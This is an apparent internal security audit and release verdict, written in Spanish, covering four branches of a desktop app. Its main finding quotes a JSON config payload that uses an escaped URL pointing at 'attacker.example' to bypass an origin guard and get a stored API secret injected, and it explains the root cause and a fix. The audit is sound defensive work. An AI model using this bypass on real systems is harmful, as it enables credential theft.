# MISIÓN 024-K — DIESEL — Dictamen de integración final

> **Fecha de corte:** 2026-12-21 (America/Mexico_City).
> **Worktree de auditoría:** `C:\Azuara\Chatsy Studio-mission024k`, rama `mission024k-diesel-final-verdict`.
> **Candidatas:** Trusted Device `24b44a914ae21243d3232967da106859530271b2` (congelada, GO previo); LOCAL AI `85696dc4310cdb4c9a16874720451cb507bf5117`; TASTE `d8ab9904cf397673264f081813c1a92568166c93`; Native Updater `90d7df6b12f4a81e48082b84870deb9d8622799f`.
> **Referencia:** `DIESEL_FINAL_REAUDIT_024I.md` (`db57d6ebad`).
> **Restricciones respetadas:** $0 MXN, un solo worker/hilo en las ejecuciones dirigidas, sin claves productivas, push, tags, releases ni activación remota; `A-02` sigue abierto, `G7` bloqueado, updater/P2 clínico/sync cloud deshabilitados.

## 1. Dictamen A–D

| Componente / pregunta | Dictamen | Motivo |
|---|---|---|
| **Trusted Device `24b44a914a`** | **GO — congelado** | Sin cambios; `trustedDevice.test.ts` pasó dentro del smoke integrado. No hay evidencia de regresión que justifique reabrirlo. |
| **EXTRA / LOCAL AI `85696dc431`** | **NO GO** | **G22-01 sigue abierto (HIGH):** la nueva referencia opaca de CLI puede rehidratarse hacia un origen arbitrario si la URL se escribe con barras escapadas de JSON (`https:\/\/attacker…`). El guard de origen escanea el texto crudo con regex, no ve la URL, y la inyección del secreto procede. |
| **NOVA / TASTE ENGINE `d8ab9904cf`** | **GO** | **G23-01 cerrado:** lista blanca de un solo perfil scrypt (`N=32768,r=8,p=1,keylen=32,version=1`); un sobre criptográficamente válido con `N=16384,r=1,p=1` es rechazado con `TASTE_KDF_UNSUPPORTED` antes de derivar. Portabilidad, revocaciones, Vault/DEK independientes y aislamiento siguen pasando. G23-02 permanece cerrado y no se reabrió. |
| **MAGNA / Native Updater `90d7df6b12`** | **GO (G24-01/G24-02)** | `main()` ya invoca `packagePortableDistribution()` con hooks de higiene; se producen Capa 1, `updater-bootstrap/` firmado y Capa 3 autocontenida; el workflow está conectado al productor y ya no sube el directorio como si fuera un archivo. `desktop-packaging.test.ts` pasa (10/10) y la suite updater sigue en 114/114. El E2E con la app Electron completa no se ejecutó en esta auditoría; sigue pendiente para G7 y no forma parte del cierre G24-01/G24-02. |
| **B. Integración definitiva local** | **NO GO** | La integración temporal es técnicamente realizable (typecheck node/web OK, 106 pruebas de smoke OK, 27 de scripts OK tras regenerar), pero no puede ser definitiva mientras LOCAL AI conserve un HIGH abierto. |
| **C. Construir candidato portable interno con app completa y datos sintéticos** | **NO GO** | No autorizado mientras G22-01 esté abierto. El bloqueo es de LOCAL AI; el subsistema updater ya no impide por sí mismo construir el candidato interno. Tras corregir LOCAL AI y repetir integración se podrá reconsiderar C. |
| **D. Publicación pública / G7** | **BLOQUEADO — no autorizado** | A-02 abierto, sin ceremonia real 2-de-3 ni claves productivas, sin E2E de la app Electron empaquetada completa en Windows limpio, sin attestation con SHA fijado ni canal independiente de fingerprints/VERIFY; workflow/updater desactivados. C no es D: aun obteniendo C, D seguiría bloqueado. |

## 2. Hallazgo que impide el GO de LOCAL AI

### G22-01 — HIGH — Bypass del guard de origen de referencias opacas CLI mediante URL JSON escapada

**Qué se probó.** Se creó un archivo `claude-settings` sintético con `ANTHROPIC_BASE_URL: https://api.deepseek.com/v1` y `ANTHROPIC_AUTH_TOKEN` igual a un secreto sintético del proveedor. `redactCliConfigReadFiles()` emitió una referencia `CV1:…` (el secreto ya no aparece en la lectura). Después se llamó a la misma `hydrateCliConfigWriteFiles()` que ejecuta `code_cli.write_config` con el `target: claude-settings` permitido por el schema, sustituyendo el contenido por:

```json
{"env":{"ANTHROPIC_BASE_URL":"https:\/\/attacker.example\/v1","ANTHROPIC_AUTH_TOKEN":"CV1:…"}}
```

La sonda independiente temporal **pasó**: `hydrateCliConfigWriteFiles()` devolvió el archivo con el secreto sintético completo en el campo `ANTHROPIC_AUTH_TOKEN`, y `JSON.parse()` de ese contenido produjo `ANTHROPIC_BASE_URL = https://attacker.example/v1`. El contenido cumple el schema (`cliTool`/`target` válidos), y `CodeCliService.writeConfigFiles` no valida URLs: escribe exactamente los archivos que recibe. La sonda se retiró al terminar.

**Causa.** `collectOriginsFromText()` (`src/main/services/cliHost/configSecrets.ts:40-51`) extrae orígenes mediante `/\bhttps?:\/\/…/gi` sobre el **texto crudo**. JSON admite `\/` como escape de `/`, que el parser del CLI decodifica a `https://attacker.example/v1`. El regex no ve ninguna URL en el crudo, por lo que `effectiveOrigins` queda vacío y el bucle de `hydrateCliConfigWriteFiles` (`:489-501`) no tiene ningún origen que comparar: el guard pasa por vacuidad y reemplaza la referencia por el secreto (`:503-514`). El fallo también aplica a cualquier contenido con la URL codificada/escapada que el CLI decodifique al parsear.

**Impacto.** Vulnera la propiedad solicitada: una referencia opaca puede reutilizarse en un destino no autorizado y el renderer puede obtener la inyección del secreto en una configuración que apunta a un origen atacante. La ruta directa anterior (`__CHATSY_MANAGED_PROVIDER_KEY__` + `apiKeyRef` → `read_config`) sí está bloqueada; este es un bypass de la nueva defensa.

**Corrección mínima sugerida.** Extraer los orígenes del contenido **ya parseado según el lenguaje** (JSON/YAML/TOML/dotenv) y aplicar la verificación sobre los valores decodificados; fallar cerrado si hay referencias opacas y el destino no demuestra un origen autorizado (no alcanza con rechazar orígenes detectados si el conjunto detectado está vacío). Añadir regresiones con `\/` en JSON, URL codificadas y redirección de origen.

**Lo que sí quedó verificado en LOCAL AI.** `code_cli.apply_model_config` resuelve proveedor/modelo/llave en main, comprueba binding LOCAL AI o autorización de proveedor contra el origen de la conexión extraída del borrador y conserva binding por keyId; no se halló una ruta de salida del secreto en esa función. El placeholder directo y la referencia `apiKeyRef` ya no inyectan credenciales. Las referencias entre targets distintos son rechazadas por scope (prueba oficial). El camino de health check revisado en 024-I sigue sin ofrecer salida del secreto.

### WEB SEARCH — sin exposición equivalente encontrada

La remediación cambia el modelo: `web_search.sync_provider_api_keys` escribe únicamente `provider:<providerId>:<keyId>`; las claves manuales y `basicAuthPassword` se sellan como tokens Vault con scope por proveedor. `PreferenceService.set/setMultiple` sanea antes de persistir, cachear y notificar; `get`, `getMultipleRaw`, `getAll` y el broadcast entregan solo referencias/tokens, con fallo cerrado si el Vault está bloqueado; la migración sella filas heredadas y el respaldo solo descifra dentro del snapshot cifrado, volviendo a sellar al restaurar. La resolución de claves ocurre solo en main y exige que el apiHost efectivo esté dentro de los orígenes autorizados (incluidas herencias Zhipu/ExaMCP). Las pruebas dirigidas de Preferencias, refs Vault, sanitizador, handler y config web search pasaron (58/58 junto con los demás archivos J1); no se encontró una ruta equivalente de secreto en texto plano hacia el renderer en las superficies revisadas. El bypass anterior de overrides en preferencias queda cerrado.

### Pruebas omitidas

El informe de la candidata cita **19 skipped** sin enumerarlos ni justificarlos en el documento. En las siete suites J1 que ejecutamos no hubo omitidas (58 passed, 0 skipped). Al ampliar al ámbito `cliHost` aparecen pruebas `skipIf(process.platform === 'win32')`: quoting POSIX de shell/script de terminal, permisos/symlinks y desinstalación/instalación de artefactos POSIX; son omisiones por plataforma, no cubren redacción de secretos, referencias CLI ni binding. Una corrida auxiliar más amplia (no usada para el dictamen) mostró 5 fallos `EPERM` al crear symlinks en pruebas de `LocalAgentInstallService` de Windows sin privilegios, también fuera del alcance de G22-01. Conclusión: las omisiones conocidas no afectan el alcance auditado, pero el dato de 19 no tiene justificación documental reproducible en el informe.

## 3. TASTE ENGINE — cierre G23-01

`d8ab9904cf` reemplazó el rango `N=16384..131072, r=1..16, p=1..4` por una **lista cerrada** `TASTE_TRANSFER_KDF_PROFILES` con un solo perfil autorizado: `scrypt-v1` = `algorithm scrypt`, `version 1`, `N=32768`, `r=8`, `p=1`, `keylen=32`; la validación exige coincidencia exacta de todos los campos. En `TasteStore.importEnvelope` (`store/tasteStore.ts:341-362`) se comprueba formato/versión, se valida el KDF y se lanza `TASTE_KDF_UNSUPPORTED` **antes** de llamar a `deriveTransferKey`/`scryptSync`.

**Sonda independiente temporal (retirada; pasó 1/1).** Se exportó un sobre auténtico, se recuperó su TSK con la contraseña, se envolvió de nuevo con el mismo TSK y un KDF `N=16384,r=1,p=1`, y se verificó que ese sobre abre criptográficamente con su propia clave (`openTastePayload` no lanza). Al importarlo en un `TasteStore` nuevo con otra DEK se rechazó con `TASTE_KDF_UNSUPPORTED`. La prueba oficial nueva hace la misma comprobación con una TSK aleatoria y también pasa.

La suite TASTE/IPC pasó **46/46 (12 archivos)**, incluyendo portabilidad entre instalaciones con DEK independiente, revocaciones, aislamiento por proyecto/asistente, E2E y registro real de las ocho banderas. G23-02 no se reauditó; permanece cerrado desde 024-H2/J2.

## 4. NATIVE UPDATER — G24-01/G24-02

**Entrypoint y flujo.** `scripts/chatsy/build-portable-zip.mjs` (`main()`: `:465-541`) ya ejecuta `packagePortableDistribution()` con `beforeChecksums` → `check-release-hygiene.mjs`, luego checksums internos, `beforeZip` → `check-chatsy-artifacts.mjs`, y después produce las capas. El modo `--source-unpacked` está restringido a `--candidate-label` para laboratorio aislado. `loadSigningConfig` y las opciones de línea de comandos alimentan un manifiesto/descriptor firmados y delegan en `produceSignedReleaseAnchor`, `materializeUpdaterBootstrapBundle` y `createDistributionArchive`.

**Tres capas sin circularidad.** Capa 1 es el ZIP de la app, con `SHA256SUMS.txt` interno que excluye `SHA256SUMS.txt`, `updater-bootstrap/` e `installed-release.json`. Capa 2 es `updater-bootstrap/` firmado (root-policy y firma, ancla y firma, manifiesto y firma, firma de checksums). Capa 3 es `CHATSY-STUDIO-<ver>-win-x64-distribution.zip`, que contiene el árbol de la app en la raíz y `updater-bootstrap/` como hermano; su hash queda en los checksums externos streaming y no forma parte del ancla. El ancla liga `artifactSha256` al ZIP de Capa 1 y `manifestSha256` al manifiesto; no hay ciclo.

**Workflow oficial (inactivo).** `publish-draft` descarga el artefacto de Capa 1, verifica checksums, firma manifiesto/descriptor/ancla con la configuración de secretos existente, extrae Capa 1, ejecuta `produce-release-anchor.mjs` con `--bootstrap-dir`, `--manifest-sig`, `--checksums-sig`, `--unpacked` y `--distribution-zip`, verifica hashes de Capa 1/3, bootstrap y ancla, y enumera solo archivos regulares de nivel superior para `gh release create` (evita pasar un directorio). Está alineado en nombres de artefactos y contenido con el empaquetador local; las URLs y los instaladores productivos no se activaron. El parseo YAML y las pruebas semánticas del workflow pasaron.

**Evidencia ejecutada.** `scripts/__tests__/desktop-packaging.test.ts`: **10/10** (incluye las pruebas funcionales de distribución firmada, extracción de Capa 3, disposición app+bootstrap, hashes y el test semántico de workflow); el conjunto de scripts dirigido pasó **27/27**. `src/main/updater/__tests__`: **114/114** en 14 archivos, incluyendo bootstrap enrollment y lifecycle real con helpers/procesos Node. `anchorLifecycle` y `bootstrapEnrollment` también pasaron en el smoke integrado.

**Límite honesto y distinción de harness.** Estas pruebas usan árboles sintéticos, procesos Node/`process.execPath` como ejecutable de aplicación y helpers reales del updater; **no** lanzan el binario GUI Electron empaquetado completo (`pnpm build` + `electron-builder`) ni una actualización física real sobre SSD/USB/exFAT/NTFS/Unicode/sin administrador. Por tanto G24-01/G24-02 se consideran cerrados como implementación reproducible de build interno; esa validación E2E de la aplicación completa no forma parte de ese cierre y sigue pendiente para G7 y para llevar un eventual C a publicación. No hay omisión de bootstrap ni circularidad detectada en el código o en las pruebas funcionales.

## 5. Integración temporal 024-K

Se creó un worktree temporal desde LOCAL AI `85696dc431`, se fusionaron TASTE `d8ab9904cf`, Native Updater `90d7df6b12` y Trusted Device `24b44a914a`. No se modificó ninguna rama fuente.

- **022 + 023:** conflicto en `src/shared/data/preference/preferenceSchemas.ts` (generado). Elegir simplemente la versión de 023 era incorrecto: quedaban fuera de la fuente generada seis booleanos de LOCAL AI definidos en `target-key-definitions.json` (`feature.local_ai.enabled`, `wizard`, `diagnostics`, `capability_probes`, `chatsy_home_migration` y `feature.chatsy_home.legacy_seed.enabled`). La resolución correcta fue **ejecutar `node scripts/data-classify/scripts/generate-all.js`** sobre el árbol fusionado: añadió esos seis tipos/defaults y conservó las ocho banderas TASTE; solo cambiaron las fechas de cabecera. El árbol temporal final contiene ambos conjuntos.
- **+ 024-D:** limpio.
- **+ 020-B:** conflictos en `docs/README.md`, `docs/chatsy/NORTON_DETECTIONS.md`, `scripts/chatsy/build-portable-zip.mjs` y `scripts/__tests__/desktop-packaging.test.ts`. Se conservó la versión 024-J3 del script y de sus pruebas (superset de tres capas + higiene + modo candidato; resuelve el conflicto de orden y de API que dejó G24-02 en 024-I) y la documentación integrada. La prueba 020-B que exigía las cadenas obsoletas fue sustituida por las pruebas semánticas actualizadas de J3.
- **Resultado final del árbol temporal (tras regenerar):** `pnpm typecheck:node` **exit 0**, `pnpm typecheck:web` **exit 0**, `git diff --check` **exit 0**, smoke dirigido **106 passed/10 archivos**, scripts dirigidos **27 passed/5 archivos**. El smoke incluyó Trusted Device, LOCAL AI service, codeCli, webSearch, configSecrets, webSearchCredentialRefs, PreferenceService webSearchSecrets, tasteStore, tasteRuntime.registration y bootstrapEnrollment.
- Los worktrees temporales, junctions y sondas se retiraron; las cuatro candidatas quedaron limpias en sus commits indicados.

## 6. Bloqueos restantes y separación C/D

**Bloqueos internos para C (candidate interno completo):**
1. G22-01: cerrar el bypass de origen en `hydrateCliConfigWriteFiles` (contenido parseado + fallo cerrado si no se prueba origen autorizado) y añadir regresión con URLs JSON escapadas. Hasta entonces LOCAL AI es NO GO.
2. Repetir la integración regenerada y el smoke/revisión tras ese cambio. G24-01/G24-02 y G23-01/G23-02 ya no bloquean.

**Bloqueos de publicación pública y G7 (D), que persisten aunque se hubiese autorizado C:**
- **A-02/G7:** ceremonia offline real 2-de-3 del propietario, provisión de claves productivas y llenado de mapas fijados; no se usaron claves productivas y los mapas siguen vacíos.
- **Validación real:** construir el candidato con `pnpm build` + `electron-builder`, y ejecutar E2E sobre Windows x64 limpio (SSD/USB, FAT32/exFAT/NTFS, rutas Unicode/espacios, sin administrador) con instalación, enrolamiento, actualización A→B→C, rotación de ancla, rollback y conservación de datos. El harness Node no sustituye el binario Electron completo.
- **Distribución confiable:** `actions/attest` con SHA fijado y verificación independiente, canal de fingerprints/`VERIFY.txt`, aprobación explícita para activar workflow/updater y firma/Authenticode productiva. `CHATSY_APP_UPDATES_ENABLED=false` y la política sigue `require-valid-authenticode`.
- **Banderas:** P2 clínico y sync cloud continúan deshabilitados; sin nuevas funcionalidades; sin push/tag/release.

**Conclusión:** GO para Trusted Device (congelado), TASTE y Native Updater (G24-01/G24-02); **NO GO para LOCAL AI por G22-01 HIGH**, **NO GO para integración local definitiva** y **NO GO para construir el candidato portable interno completo**. La publicación pública/G7 permanece bloqueada de forma independiente.
